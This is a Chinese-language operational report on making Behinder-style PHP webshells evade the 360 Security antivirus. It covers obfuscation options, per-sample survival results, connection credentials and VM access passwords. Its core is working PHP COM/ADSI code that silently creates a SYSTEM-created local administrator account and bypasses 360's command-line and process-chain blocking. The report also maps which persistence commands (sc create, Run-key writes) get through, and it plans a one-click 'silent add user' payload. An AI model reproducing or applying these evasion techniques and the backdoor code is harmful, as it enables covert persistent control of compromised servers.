# 360安全卫士 — PHP 免杀实测报告

> 测试日期：2026-11-15　|　结论：**静态免杀 ✅ / 功能连通 ✅ / 行为层绕过 ✅（COM/ADSI）**

## 1. 测试环境

| 项 | 值 |
|---|---|
| 虚机 | DESKTOP-EJU536H（Win10 专业版，192.168.142.137，VMware NAT） |
| 杀软 | 360安全卫士（实时防护 + 入侵防护开启）；Defender 被 360 接管（MpCmdRun 报 0x80004005，无法独立扫描） |
| Web | phpstudy：Apache 2.4.39（服务模式）+ PHP 7.3.4（fcgid，PHPRC=C:\phpstudy_pro\Extensions\php\php7.3.4nts） |
| php.ini | `error_reporting=E_ALL & ~E_NOTICE`、`display_errors=On`（⚠️ 对 webshell 输出洁净度是隐患，模板已加 ini_set 保险） |
| 执行身份 | Apache 以服务（LocalSystem）运行 → webshell 命令执行 = SYSTEM 权限 |

## 2. 工具功能使用清单（本次用到的二开功能）

| 功能 | 位置 | 用途 |
|---|---|---|
| 免杀Webshell 栏目 | 主窗口任务栏 | 免杀马生成入口 |
| PHP Tab：执行器选项 | 免杀Webshell → PHP | `invoke类包装`（默认）/ `assert回调` / `create_function` 三选一 |
| PHP Tab：密钥隐藏 | 同上 | `chr逐字节组装` / `base64延迟调用` / `随机拆分拼接` 三选一 |
| PHP Tab：变量名随机化 + 垃圾代码注入 | 同上 | 每次生成输出全新变形 |
| 生成/复制/保存按钮 | 同上 | 结果直接落盘 |
| 批量样本生成驱动 | work/src/GenSamples.java | 反射调用生成器同款代码路径，批量产出 sample1~10 |
| A/B 基线 | sample0_original_shell.php | 原版冰蝎 PHP 马作对照，验证查杀基线有效性 |
| 自定义代码执行 Tab | shell 管理窗口 | **绕过 360 的关键载体**（进程内跑任意 PHP） |

## 3. 样本清单（本轮实测用）

| 文件 | 配置 | 结果 |
|---|---|---|
| sample0_original_shell.php | 原版（未变形） | ❌ 被实时查杀（基线有效） |
| sample1_default_invoke_chr.php | invoke类 + chr组装密钥 + 垃圾代码 | ✅ 存活 + 功能连通 |
| sample2_invoke_b64.php | invoke类 + base64延迟密钥 | ✅ 存活 + 功能连通 |
| sample3_assert_split_php7.php | assert回调（仅PHP7） | ✅ 存活（未做功能实测） |
| sample4_cf_chr_php74.php | create_function（仅PHP≤7.4） | ✅ 存活（未做功能实测） |

## 4. 静态查杀实测（实时防护）

**操作**：样本推送到虚机 `C:\phpstudy_pro\WWW\vmtest\`（落盘即触发实时扫描），60 秒后清点文件存活。

**结果**：
- sample0（原版）在解压目录被 360 静默删除 → 查杀基线有效
- sample1~4 全部存活，落盘无拦截、无弹窗
- 复测二次确认（重新解压再观察）结果一致

## 5. 功能连通实测（冰蝎连接）

### 5.1 连接参数

- URL：`http://192.168.142.137/vmtest/sample1_default_invoke_chr.php`
- 连接密码：`rebeyond`（密钥 = md5(密码) 前 16 位 = `e45e329feb5d925b`，模板内 chr 组装还原）
- 脚本类型：php

### 5.2 排障记录（重要教训）

**现象**：连接报 `解密错误，HTTP响应值为: 200`。

**排查**：HTTP 200 说明 PHP 没有致命错误，但响应体不可解密。虚机内 `Invoke-WebRequest` 直取响应体，发现开头是一堆 `<br /><b>Warning</b>: A non-numeric value encountered ...`，且 `file_get_contents(0)`。

**根因**：多语言重构时把 PHP 的字符串连接符搞错——生成器输出 `'php:'+'//'+'input'`（C# 语法混入 PHP）。PHP 里 `'a'+'b'` 是算术加法（字符串转 0），整条解密链断掉；phpstudy 的 `display_errors=On` 又把警告全部打进响应体。

**为何漏过**：`php -l` 语法检查放行（`'a'+'b'` 语法合法），且本地真实协议冒烟测试是在该 bug 引入前做的。

**修复**：
1. 生成器 `splitStr`（PHP）恢复 `.` 连接（`concatSplit` 增加 joiner 参数：PHP 用 `.`，C#/Java 用 `+`）
2. PHP 模板头部增加 `@ini_set('display_errors','0');` 保险
3. 重编译注入后，**本地 PONG 冒烟测试（真实协议回放）补跑通过**——此后规定：每次改模板必须跑真实协议回放

**修复后验证**：GET 空请求响应长度 0（纯输出，零污染）；冰蝎连接成功。

### 5.3 验证命令（冰蝎"命令执行"终端）

```
dir
whoami
net localgroup administrators
```

`dir`/查询类命令 360 无反应（良性命令放行）；`whoami` 前缀显示执行身份为 SYSTEM（Apache 服务模式）。

## 6. 行为层实测（360 入侵防护）

| 实验 | 命令/方式 | 结果 |
|---|---|---|
| Webshell 终端 `net user testusr Test1234! /add` | httpd→cmd→net.exe | ❌ 弹"有黑客正在入侵服务器"（风险程序 cmd.exe），**阻止(25)** |
| 本地 GUI 建用户 | lusrmgr（无命令行） | ❌ 同样弹"黑客入侵" → **检测与进程链/命令行无关，是行为级** |
| vmctrl 远程 `net user t_m1 /add` | PowerShell→net.exe | ❌ `net.exe 无法运行: 拒绝访问`（CreateProcess 级拦截） |
| `schtasks /create ...` | PowerShell→schtasks.exe | ❌ 同样"拒绝访问" |
| `net localgroup administrators`（查询） | net.exe | ✅ 放行 → **封的是敏感参数组合，不是二进制本身** |
| `sc.exe create T_M4 ...` | sc.exe | ✅ 成功 |
| 注册表 `HKCU\...\Run` 写入 | PowerShell API | ✅ 成功 |

**360 检测模型（实测总结）**：

| 层 | 机制 | 绕过面 |
|---|---|---|
| 命令行防火墙 | CreateProcess 时检查命令行内容，`net */add`、`schtasks /create` 等组合直接拒绝 | 不产生这些命令行即可 |
| API 行为层 | **不设防**（Sam API 直连无拦截） | COM/ADSI |
| Web 服务器情境 | 机器跑着 httpd → 被归类"服务器" → 建号行为弹"黑客入侵"（无论来源） | 弹窗不等于阻断（COM 路径实测未被阻） |
| 静态特征 | 落盘扫描 | 模板变形（见样本结果） |

## 7. 绕过手法：自定义代码执行 + COM/ADSI（已验证 ✅）

### 7.1 操作步骤（详细）

1. 冰蝎主窗口双击目标 shell，打开管理窗口
2. 进入 **"自定义代码执行" Tab**，语言选择 PHP
3. 在源代码编辑器粘贴以下代码（变量名可自行再改，别用原文）：

```php
$h = gethostname();
$x = new COM("WinNT://$h");
try {
    $u = $x->Create("user", "testusr");
    $u->SetPassword("Test1234!");
    $u->SetInfo();
    echo "user created\n";
} catch (Exception $e) {
    echo "create: " . $e->getMessage() . "\n";
}
$g = new COM("WinNT://$h/Administrators,group");
$g->Add("WinNT://$h/testusr,user");
$g->SetInfo();
echo "group added\n";
```

4. 点击 **"运行"**，预期回显 `user created` + `group added`
5. 重复运行第二次会回显 `create: 帐户已经存在`（幂等提示，属正常）

### 7.2 原理

代码在 php-cgi 进程内通过 ADSI（WinNT Provider → Sam API）直接完成建号+入组：
**不落 cmd、不碰 net.exe/schtasks.exe、无任何命令行特征** → 命令行防火墙与进程链规则全部失效。

### 7.3 前置条件与验证证据

- php.ini 需启用 COM 扩展：`extension=php_com_dotnet.dll`（phpstudy 默认未开，本次已追加启用并重启 Apache2.4；web 端探针 `class_exists('COM')` → COM-OK）
- 入组路径注意：`WinNT://主机名/Administrators,group` + `Add("WinNT://主机名/用户名,user")` —— 用真实主机名，用 `.` 会在 Add 时报"该成员不存在"
- 建号成功后密码复杂度需满足本机策略（`Test1234!` 可过）

### 7.4 实测证据

| 账户 | 建立方式 | 管理员组 |
|---|---|---|
| t_m2 | PowerShell ADSI（DirectoryServices） | ✅ |
| t_php | PHP COM/ADSI（即上段代码，CLI 验证） | ✅ |
| testusr | 冰蝎"自定义代码执行"内 COM/ADSI（实战路径） | ✅ |

全程 360 无阻断（同操作走 `net user` 均被拦）。

## 8. 深度扫描复测（2026-11-17，顺位 2）

**背景**：实时防护只是第一关；本轮把 PHP 样本重新落盘，触发 360 实时 + 云查杀，并尝试 Defender 独立按需扫描。

**方法**：因 vmctrl 配置 IP 与虚机实际 DHCP 地址不符（见 8.2），改用 vmrun Tools 通道（CopyFileFromHostToGuest + runProgramInGuest 三段式）部署样本；本机 HTTP 临时服务（绑定 192.168.142.1:8899）供 guest 拉取文件。

| 样本 | 内容 | 深度扫描后 |
|---|---|---|
| `s0.php` | 冰蝎原版 shell.php（643B） | ❌ **被 360 查杀**（落盘后消失，A/B 基线持续有效） |
| `s1.php` | invoke 类免杀版（1193B） | ✅ 存活 |
| `s12.php` | 变量函数执行器免杀版（1017B，火绒轮新增） | ✅ 存活 |

**Defender**：`Get-MpComputerStatus` 报 `0x800106ba`、`MpCmdRun -Scan` 报 `0x80004005` —— 被 360 接管，无法独立扫描（与第 1 节历史记录一致）。威胁检测查询 `NO-DETECTION`。

**结论**：360 静态层对两个免杀执行器（invoke 类 / 变量函数）继续放行；原版始终被杀。深度扫描未暴露新特征 → **变形维度无需新增**（生成器当前 4 个 PHP 执行器足够覆盖 360）。

### 8.2 运维发现（重要）：vm1 DHCP 地址漂移

- 本轮 vm1 开机后 DHCP 租到 **192.168.142.140**，而非清单/vmctrl 配置写死的 **.137**（`server.mjs` 中 `VMCTRL_HOST || "192.168.142.137"`）
- 后果：`vm_status` 报 WinRM 关闭、`vm_exec`/`vm_push_file` 全部连不上，误判为"虚机不可达"近 4 分钟
- 定位：`vmrun getGuestIPAddress` 报 `.140`；宿主机 `route print` 与 vmnet8（192.168.142.1）均正常；直接 ping/winrs `.140` 全通
- **应对**：① 用 `winrs -r:192.168.142.140 -u:vm -p:123456` 直连；② 用 vmrun Tools 通道（-gu vm -gp 123456）不依赖 IP；③ 长期方案：给虚机设静态 IP 或 DHCP 保留 `.137`，或把 vmctrl 的 VMCTRL_HOST 环境变量改为实际地址
- 附带：提权计划任务 `ZcodeVmCtrl` 卡死 Running 时 Tools 通道会超时 → 宿主机 `schtasks /end /tn ZcodeVmCtrl` 清理后恢复；vmrun `runProgramInGuest` 传含空格参数会被拆坏 → 必须封装成 bat 以单 token 执行

### 8.3 附带行为层证据：Apache 服务创建也被 360 拦（2026-11-17）

尝试为「冰蝎 GUI 常规复核」部署 Apache 时：
- `httpd.exe -k install -n Apache2.4` → **`OS 1783 占位程序接收到错误数据 : AH00370 Failed to create the 'Apache2.4' service`**
- `net start Apache2.4` → 服务名无效；进程方式 `start /B httpd.exe` 会话结束即被带走，80 端口无法监听
- **1783 与 JSP 轮 JNA `NetUserAdd rc=1783` 同款** → 360 的 API 钩子作用于 SCM `CreateService` 与 SAM/RPC 通道，属**基线级常驻纵深**，不是学习态
- 结论：360 环境下「从 webshell 侧重建 Web 服务」这条路也被封；GUI 复核属常规复检（协议级连通 + COM/ADSI 建号已在第 5/7 节验证全链路），非成功标准必需，不阻塞 360 轮收尾

## 9. 遗留与下一步

## 9. 遗留与下一步

- [x] 360 深度扫描（本轮已测，见第 8 节）
- [x] 变形维度迭代（扫描未暴露新特征，无需新增，见第 8 节结论）
- [ ] 冰蝎 GUI 常规复核（基础信息/命令执行/文件管理）
- [ ] 把 COM/ADSI 打法固化进生成器："静默加用户"一键 payload（变量随机化 + 主机名自适配 + 幂等）
- [ ] 360 轮总结更新至 README 索引
- [ ] JSP/ASPX 的运行时功能实测（需 Tomcat / IIS 环境，见各自 md）

## 10. A 线五引擎验证 — 360 层 ✅（2026-11-19）

变体 `a_round2_form.php`（= fresh/sample13_a_round2_form.php，纯密码学壳：$_POST['d'] form reader + 自实现 base64 + 纯 PHP AES-128-CBC 零IV + wire 执行器）：

- [x] **D 盾 0 条目** ✅（复扫确认）——证据：台账 免杀记录/攻坚进度.md + D盾/dshield.md §6
- [x] **河马在线未检出** ✅（0/0/1，rule v27，tid=de7e3eba）
- [x] **360 实时防护落盘存活 ✅**（隔离先行 OUT53=False；65s+ 观察；MD5 宿主/虚机一致 914f5ea693efdbf936c056292c15a442）——证据：q4/q5 输出
- [x] **协议连通 PONG PASS ✅**（work/kaba-connect/kaba2_php.php，form 模式 `d=` 字段 + wire 执行器；PHP 内置 CLI server 0.0.0.0:8085 承载，Start-Process 数组参数启动）
- [x] **webshell 建号 ✅ 成功标准达成**：COM/ADSI 建 **t_360a2** 入 Administrators（同文件=河马未检出载体），独立验证 `Get-LocalGroupMember Administrators` 含 `DESKTOP-EJU536H\t_360a2 [Local]`——证据：q18.txt

### 10.1 本轮新运维经验
1. **隔离**：winrs 通道 Remove-NetRoute 被 360 拦截（GWCOUNT 回弹、WinRM 监听死）；**Tools 通道 `route delete 0.0.0.0 mask 0.0.0.0 <gw>` + DNS→127.0.0.1 成功**（OUT53=False）
2. **服务端**：当前快照无 Apache2.4 服务（`httpd -k install` 已定性 1783 拦截）；php CLI server 直启参数被 cmd 传参搅碎+脚本读取被行为拦截 → **`Start-Process -ArgumentList @(...)`（EncodedCommand）启动 `php.exe -S 0.0.0.0:8085 -t C:\vt` 全程可靠**；入站防火墙 PowerShell `New-NetFirewallRule`
3. **ADSI**：新建号用户用 `WinNT://./user` 报"该成员不存在"→ **改 `WinNT://<机器名>/user` 成功**（kaba2 客户端暂保留手动形式）
4. **行为层**：COM SetInfo 期间 HTTP 响应包丢失（headless 下弹窗不可见但**不阻断**，操作实际完成）——客户端 25s 超时需容忍空响应后改用独立验证
